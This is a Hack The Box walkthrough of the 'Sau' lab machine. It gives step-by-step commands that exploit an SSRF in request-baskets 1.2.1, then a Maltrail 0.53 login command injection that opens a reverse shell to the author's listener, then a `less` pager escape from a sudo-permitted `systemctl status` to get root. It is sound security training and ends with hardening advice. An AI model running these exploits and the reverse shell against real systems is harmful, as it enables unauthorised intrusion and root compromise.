---
title: "Sau 🧺"
date: 2026-12-03
summary: "An easy-difficulty Linux lab chaining an SSRF in request-baskets to reach an internal Maltrail instance, an unauthenticated command injection in Maltrail's login for a foothold, and a sudo-permitted systemctl status whose less pager escapes to a root shell."
platforms: ["Hack The Box"]
tags: ["Linux"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Sau machine card"
  hidden: true
---

In this walkthrough, we will be compromising Sau, an easy-difficulty Linux machine from Hack The Box. The engagement starts with VPN access to a single host running SSH and a request-baskets 1.2.1 instance on port 55555, and no credentials. That version is vulnerable to CVE-2023-27163, a server-side request forgery, so we create a basket that forwards to port 80 on the host itself, a port Nmap reports as filtered, and find a Maltrail 0.53 instance there. An unauthenticated command injection in Maltrail's login gives us a reverse shell as `puma`. `sudo -l` shows `puma` can run `systemctl status trail.service` as root, and systemd 245 opens that output in `less` without its secure mode. A shell escape from the pager gives us root.

![Sau machine card](images/machine-card.png)

Created by: [sau123](https://app.hackthebox.com/machines/Sau)

Let's get started.

## Scope

**Target:** `10.129.93.171`

## Nmap

We scan every port with `-p-`, pulling service versions with `-sV` and the default script set with `-sC`.

```
nmap -p- 10.129.93.171 -sC -sV
```

```
PORT      STATE    SERVICE VERSION
22/tcp    open     ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 aa:88:67:d7:13:3d:08:3a:8a:ce:9d:c4:dd:f3:e1:ed (RSA)
|   256 ec:2e:b1:05:87:2a:0c:7d:b1:49:87:64:95:dc:8a:21 (ECDSA)
|_  256 b3:0c:47:fb:a2:f2:12:cc:ce:0b:58:82:0e:50:43:36 (ED25519)
80/tcp    filtered http
8338/tcp  filtered unknown
55555/tcp open     http    Golang net/http server
|_http-title: Did not follow redirect to /web
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.0 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Fri, 04 Dec 2026 02:16:44 GMT
|     Content-Length: 75
|     invalid basket name; the name does not match pattern: ^[wd-_\.]{1,250}$
|   GenericLines, Help, LPDString, RTSPRequest, SIPOptions, SSLSessionReq, Socks5: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 302 Found
|     Content-Type: text/html; charset=utf-8
|     Location: /web
|     Date: Fri, 04 Dec 2026 02:16:28 GMT
|     Content-Length: 27
|     href="/web">Found</a>.
|   HTTPOptions: 
|     HTTP/1.0 200 OK
|     Allow: GET, OPTIONS
|     Date: Fri, 04 Dec 2026 02:16:28 GMT
|     Content-Length: 0
|   OfficeScan: 
|     HTTP/1.1 400 Bad Request: missing required Host header
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|_    Request: missing required Host header
```

![Nmap scan output](images/nmap-scan.png)

*Nmap scan: SSH on 22 and a Go HTTP server on 55555, with 80 and 8338 filtered*

SSH is on 22, and 55555 is a Go HTTP server that redirects to `/web` and rejects unknown paths as an invalid basket name. Nmap reports 80 and 8338 as filtered, which means something blocks its probes, so it cannot tell whether anything is listening there. Before turning to 55555, we check whether SSH accepts password authentication.

```
ssh root@10.129.93.171
```

```
The authenticity of host '10.129.93.171 (10.129.93.171)' can't be established.
ED25519 key fingerprint is: SHA256:eUmHwwBfjAwU5g1joD4ALaRbYE5ZzLkBhJz7MQuBBLQ
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:21: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.93.171' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
root@10.129.93.171's password: 
```

![SSH password prompt](images/ssh-password-auth.png)

*SSH prompting for a password, confirming password authentication is enabled*

SSH prompts for a password, so password authentication is on. With nothing to try against it, we move to port 55555.

## HTTP (Port 55555)

We browse to `/web` on port 55555.

```
http://10.129.93.171:55555/web
```

![request-baskets web interface](images/request-baskets-web.png)

*The request-baskets web interface on port 55555, with version 1.2.1 in the footer*

The page creates baskets that collect and inspect HTTP requests, and the footer reads `Powered by request-baskets | Version: 1.2.1`. Searching that version turns up CVE-2023-27163.

## Maltrail Access

CVE-2023-27163 is a server-side request forgery in request-baskets up to 1.2.1. By default anyone can create a basket, and the basket API at `/api/baskets/{name}` accepts any forward URL, internal addresses included, so the server relays whatever the basket receives to services we cannot reach from outside. [entr0pie's PoC](https://github.com/entr0pie/CVE-2023-27163) creates a basket with `proxy_response` on, so the server returns the target's response to us, and `expand_path` on, so anything after the basket name is appended to the forward URL. Port 80 is filtered from outside, so we point the basket at `127.0.0.1:80` to make the request from the host itself.

```
wget https://raw.githubusercontent.com/entr0pie/CVE-2023-27163/main/CVE-2023-27163.sh

chmod +x CVE-2023-27163.sh

bash ./CVE-2023-27163.sh http://10.129.93.171:55555/ http://127.0.0.1:80
```

```
Proof-of-Concept of SSRF on Request-Baskets (CVE-2023-27163) || More info at https://github.com/entr0pie/CVE-2023-27163

> Creating the "limelq" proxy basket...
> Basket created!
> Accessing http://10.129.93.171:55555/limelq now makes the server request to http://127.0.0.1:80.
> Authorization: 58cTso7DA8Gk7TbfDfxBykzLEIHlGVEyN791GN54DIpa
```

![SSRF basket created](images/ssrf-basket.png)

*entr0pie's PoC creating the limelq basket and pointing it at port 80 on the host*

The PoC creates the basket `limelq` and prints the token that manages it, which we do not need. We load the basket in the browser.

```
http://10.129.93.171:55555/limelq
```

![Maltrail through the basket](images/maltrail-ssrf.png)

*Maltrail 0.53 served from port 80 on the host through the limelq basket*

Port 80 answers with Maltrail, a malicious traffic detection system, running version 0.53.

## Shell as puma (user.txt)

Maltrail 0.53 has an unauthenticated command injection in its login handler, tracked as CVE-2025-34073. It drops the `username` field of a POST to `/login` into a shell command run through Python's `subprocess.check_output`, so shell metacharacters in that field run as commands with no valid login needed. [Hummingbird](https://github.com/SethJGibson/Hummingbird-Maltrail-RCE-PoC) sends that request with a base64-encoded Python reverse shell in the field, which the server decodes and pipes to `sh`. We point it at the basket rather than at Maltrail, and `expand_path` turns `/limelq/login` into a request for `/login` on port 80.

We start Penelope, a reverse shell handler that upgrades the session to a full TTY on its own, and leave it listening on our port.

```
penelope -p 1337
```

We run Hummingbird against the basket.

```
python3 hummingbird.py 10.10.15.34 1337 http://10.129.93.171:55555/limelq
```

Update the IP and port to your own.

Penelope catches the shell.

```
whoami
```

The user flag is in `/home/puma`.

![Shell as puma and user.txt](images/user-flag.png)

*A shell as puma, with whoami returning puma and user.txt listed in /home/puma*

## Shell as root (root.txt)

We check what `puma` is allowed to run under sudo.

```
sudo -l
```

```
Matching Defaults entries for puma on sau:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User puma may run the following commands on sau:
    (ALL : ALL) NOPASSWD: /usr/bin/systemctl status trail.service
```

![sudo privileges for puma](images/sudo-privileges.png)

*sudo -l showing puma can run systemctl status trail.service as root without a password*

`puma` can run `systemctl status trail.service` as root with no password. We check the systemd version.

```
systemctl --version
```

```
systemd 245 (245.4-4ubuntu3.22)
+PAM +AUDIT +SELINUX +IMA +APPARMOR +SMACK +SYSVINIT +UTMP +LIBCRYPTSETUP +GCRYPT +GNUTLS +ACL +XZ +LZ4 +SECCOMP +BLKID +ELFUTILS +KMOD +IDN2 -IDN +PCRE2 default-hierarchy=hybrid
```

![systemd version](images/systemd-version.png)

*systemctl --version reporting systemd 245 on the host*

Searching systemd 245 turns up CVE-2023-26604, and Sploitus, an exploit search engine, has [an Exploit-DB entry](https://sploitus.com/exploit?id=EDB-ID:51674) for it.

CVE-2023-26604 affects systemd before 247. `systemctl` sends its output through the `less` pager, which stays open when the output does not fit on the screen, and under sudo that pager runs as root. `less` runs any shell command typed after `!`. From 247, systemd turns on `less`'s secure mode under sudo to block that, and 245 does not.

We run the command the rule allows.

```
sudo /usr/bin/systemctl status trail.service
```

`less` opens on the status output, and we type `!/bin/sh` at its prompt.

```
!/bin/sh
```

We check who we are.

```
whoami
```

```
root
```

![less shell escape](images/less-escape.png)

*The less escape: !/bin/sh at the pager's prompt, then whoami returning root*

We are root, and the final flag is in `/root`.

![Root shell and root.txt](images/root-flag.png)

*A root shell from the less escape with root.txt listed in /root*

## Final Thoughts

Finding Maltrail took the most thought. Nmap showed 80 as filtered, so I pointed the basket at it, and Maltrail answered. From there, I found public exploits by searching the Maltrail and systemd versions the box showed me.

An exposed request-baskets instance belongs in restricted mode, where creating a basket takes the master token. Port 80 was filtered from outside and the basket reached it anyway, so an internal service needs the same patching as an exposed one. systemd 245 opened its pager as root with the shell escape still on, so a sudo rule for systemctl needs `--no-pager` written into it.

— 0xB1rd
